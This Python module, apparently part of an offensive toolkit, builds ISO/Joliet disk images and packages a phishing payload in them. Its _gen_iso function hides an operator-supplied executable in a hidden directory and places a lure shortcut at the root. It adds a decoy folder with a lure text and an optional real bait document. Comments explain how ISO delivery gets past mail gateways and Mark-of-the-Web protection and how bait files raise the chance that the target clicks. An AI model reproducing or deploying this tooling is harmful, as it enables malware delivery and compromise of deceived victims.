# -*- coding: utf-8 -*-
"""ISO / IMG 光盘镜像生成（自 delivery.py 拆出）。"""
import base64
import os
import random
import shutil
import struct
import time
import zipfile

from .. import lnk as _lnk
from .common import (_Node, _ICO_CACHE, _tag, _safe_display, _write, _b64wrap, _SECTOR, _both16, _both32, _rec_time, _dir_rec, _pt_rec, _mangle, _joliet, _collect, _layout, _dir_children, _iso_dir_size, _joliet_dir_size, _pad, _pvd)

def build_iso(files, vol_id="DATA"):
    """把 {相对路径: bytes} 构造成一个可挂载的 ISO9660+Joliet 镜像。

    files 的键用 / 分隔，例如 {"说明.txt": b"...", "._cache/a.exe": b"..."}。
    路径任一段以 . 开头即打上 ISO 隐藏位。

    镜像布局（扇区）：
        0-15   系统区（全零）
        16     PVD（ISO9660 主卷描述符）
        17     SVD（Joliet 补充卷描述符）
        18     卷描述符集结束符
        19..   Type-L / Type-M 路径表（ISO 与 Joliet 各一份）
        ...    ISO 目录区
        ...    Joliet 目录区
        ...    文件数据区

    关键点：ISO 与 Joliet 是两棵独立的目录树，各自有自己的 LBA
    （lba / jlba）。路径表里的位置必须指向所属树的那一份，混用会让
    挂载端读到另一棵树的数据、按错误的字符集解码，表现为乱码或
    「磁盘结构损坏」。文件数据区是共享的，两棵树都指向同一份 lba。
    """
    root = _Node("", children=[])
    for rel, data in files.items():
        parts = [p for p in rel.replace("\\", "/").split("/") if p]
        cur = root
        for i, part in enumerate(parts):
            last = (i == len(parts) - 1)
            found = None
            for c in cur.children:
                if c.name.lower() == part.lower():
                    found = c
                    break
            if found is None:
                node = _Node(part, data=data if last else None,
                             children=[] if not last else None,
                             hidden=part.startswith("."))
                cur.children.append(node)
                cur = node
            else:
                if last:
                    found.data = data
                cur = found

    allnodes = _collect(root)
    dirs = [n for n in allnodes if n.is_dir]
    files_list = [n for n in allnodes if not n.is_dir]

    # ---- 1) 目录编号 + ISO Level-1 名（8.3 大写） ----
    _layout(root)
    for d in dirs:
        used = set()
        for c in _dir_children(d):
            if not c.is_dir:
                c.iso_name = _mangle(c.name, used)
        for c in _dir_children(d):
            if c.is_dir:
                c.iso_name = _mangle(c.name, used)

    # ---- 2) 目录数据长度 ----
    for d in dirs:
        d.size = _iso_dir_size(d)
        d.jsize = _joliet_dir_size(d)
    for f in files_list:
        f.size = len(f.data)

    def _pt_name(d, joliet):
        if d is root:
            return b"\x00"
        return _joliet(d.name) if joliet else d.iso_name

    def _pt_size(joliet, big):
        total = 0
        for d in sorted(dirs, key=lambda x: x.num):
            nm = _pt_name(d, joliet)
            rec = 8 + len(nm)
            if len(nm) % 2:
                rec += 1
            total += rec
        return total

    # ---- 3) 路径表尺寸（只依赖名字长度与目录个数，与 LBA 无关） ----
    pt_l_size = _pt_size(False, False)
    pt_m_size = _pt_size(False, True)
    jpt_l_size = _pt_size(True, False)
    jpt_m_size = _pt_size(True, True)

    pt_l_sec = max(1, (pt_l_size + _SECTOR - 1) // _SECTOR)
    pt_m_sec = max(1, (pt_m_size + _SECTOR - 1) // _SECTOR)
    jpt_l_sec = max(1, (jpt_l_size + _SECTOR - 1) // _SECTOR)
    jpt_m_sec = max(1, (jpt_m_size + _SECTOR - 1) // _SECTOR)

    pt_l_lba = 19
    pt_m_lba = pt_l_lba + pt_l_sec
    jpt_l_lba = pt_m_lba + pt_m_sec
    jpt_m_lba = jpt_l_lba + jpt_l_sec

    # ---- 4) 分配数据 LBA ----
    lba = jpt_m_lba + jpt_m_sec
    for d in sorted(dirs, key=lambda x: x.num):
        d.lba = lba
        lba += max(1, d.size // _SECTOR)
    for d in sorted(dirs, key=lambda x: x.num):
        d.jlba = lba
        lba += max(1, d.jsize // _SECTOR)
    for f in files_list:
        f.lba = lba
        lba += max(1, (f.size + _SECTOR - 1) // _SECTOR)
    total_sectors = lba

    # ---- 5) 路径表内容 ----
    def pt_bytes(joliet, big):
        out = bytearray()
        for d in sorted(dirs, key=lambda x: x.num):
            nm = _pt_name(d, joliet)
            par = 1 if (d is root or d.parent is root) else d.parent.num
            out += bytes([len(nm), 0])
            out += struct.pack(">I" if big else "<I", d.jlba if joliet else d.lba)
            out += struct.pack(">H" if big else "<H", par)
            out += nm
            if len(nm) % 2:
                out += b"\x00"
        return _pad(bytes(out))

    # ---- 6) 目录内容 ----
    def build_dir(d, joliet):
        lba_self = d.jlba if joliet else d.lba
        size_self = d.jsize if joliet else d.size
        parent = d.parent if d.parent is not None else d
        lba_par = parent.jlba if joliet else parent.lba
        size_par = parent.jsize if joliet else parent.size
        out = bytearray()
        out += _dir_rec(b"\x00", lba_self, size_self, 2)
        out += _dir_rec(b"\x01", lba_par, size_par, 2)
        for c in _dir_children(d):
            if joliet:
                nm = _joliet(c.name)[:128]
            else:
                nm = c.iso_name
            flags = 2 if c.is_dir else 0
            if c.hidden:
                flags |= 1                   # ISO9660 existence 位（隐藏）
            # 文件在两棵树里共用同一份数据区，必须用 lba/size
            clba = c.jlba if (joliet and c.is_dir) else c.lba
            csize = c.jsize if (joliet and c.is_dir) else c.size
            out += _dir_rec(nm, clba, csize, flags)
        return _pad(bytes(out))

    root_rec_iso = _dir_rec(b"\x00", root.lba, root.size, 2)
    root_rec_jol = _dir_rec(b"\x00", root.jlba, root.jsize, 2)

    # ---- 7) 拼装 ----
    img = bytearray()
    img += b"\x00" * (16 * _SECTOR)
    img += _pvd(vol_id, total_sectors, pt_l_size, pt_l_lba, pt_m_lba,
                root_rec_iso, joliet=False)
    img += _pvd(vol_id, total_sectors, jpt_l_size, jpt_l_lba, jpt_m_lba,
                root_rec_jol, joliet=True)
    img += bytes([255]) + b"CD001" + bytes([1]) + b"\x00" * (_SECTOR - 7)

    img += pt_bytes(False, False)
    img += pt_bytes(False, True)
    img += pt_bytes(True, False)
    img += pt_bytes(True, True)

    for d in sorted(dirs, key=lambda x: x.num):
        blob = build_dir(d, joliet=False)
        assert len(img) // _SECTOR == d.lba, ("ISO 目录位置错", len(img) // _SECTOR, d.lba)
        img += blob
    for d in sorted(dirs, key=lambda x: x.num):
        blob = build_dir(d, joliet=True)
        assert len(img) // _SECTOR == d.jlba, ("Joliet 目录位置错", len(img) // _SECTOR, d.jlba)
        img += blob
    for f in files_list:
        assert len(img) // _SECTOR == f.lba, ("文件位置错", len(img) // _SECTOR, f.lba)
        img += _pad(f.data)

    return bytes(img)


def _gen_iso(exe_path, out_dir, display, **kw):
    """光盘镜像：根目录放一个同卷标的 lnk，真身在隐藏目录里。

    为什么 ISO 好用
        * Windows 10/11 双击即挂载，用户不需要装任何软件；
        * 挂载后是只读盘符，exe 可执行，lnk 的相对路径能解析；
        * 外层只是一个 .iso，附件网关通常按压缩包/镜像放行；
        * 镜像内文件不带 Mark-of-the-Web，不触发「来自 Internet」拦截。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()

    tag = _tag(6)
    cache_dir = "._c" + tag
    real_name = "s_%s.exe" % tag
    vol = kw.get("vol") or "DATA"
    decoy = kw.get("decoy") or "资料"

    # 用 lnk.build_lnk 生成指向相对路径真身的快捷方式
    ico_tmp = None
    lnk_blob = _lnk.build_lnk(
        "%s\\%s" % (cache_dir, real_name),
        description=display,
        icon="%s\\%s.ico" % (cache_dir, tag) if kw.get("with_icon") else None,
    )

    files = {
        "打开U盘.lnk": lnk_blob,
        "%s\\%s" % (cache_dir, real_name): blob,
        "%s\\说明.txt" % decoy: ("U 盘内容已整理，请双击根目录的快捷方式查看。\r\n"
                                 .encode("gbk")),
    }

    # 真实诱饵文件：操作员上传的本机文档（pdf/docx/xlsx/图片…）原样放进
    # 诱饵目录。为什么这一步很关键，只有「说明.txt」的镜像看起来像
    # 钓鱼包，而带一份真实合同/发票的镜像，目标打开后看到的是真文件，
    # 会自然认为整个盘都是正常资料，从而更愿意点根目录的快捷方式。
    bait = kw.get("bait")
    if bait and os.path.isfile(bait):
        try:
            with open(bait, "rb") as fh:
                files["%s\\%s" % (decoy, os.path.basename(bait))] = fh.read()
        except Exception:
            pass
    if kw.get("with_icon"):
        from .bait import write_ico
        import tempfile
        tmpd = tempfile.mkdtemp(prefix="yj_ico_")
        ico_tmp = os.path.join(tmpd, "a.ico")
        write_ico(kw.get("kind_icon") or "folder", ico_tmp)
        with open(ico_tmp, "rb") as fh:
            files["%s\\%s.ico" % (cache_dir, tag)] = fh.read()
        try:
            shutil.rmtree(tmpd, ignore_errors=True)
        except Exception:
            pass

    img = build_iso(files, vol_id=vol)
    dst = os.path.join(out_dir, display + (kw.get("_ext") or ".iso"))
    _write(dst, img)
    return {"artifact": dst, "trigger": "双击挂载 → 打开根目录的 lnk",
            "iso_size": len(img)}
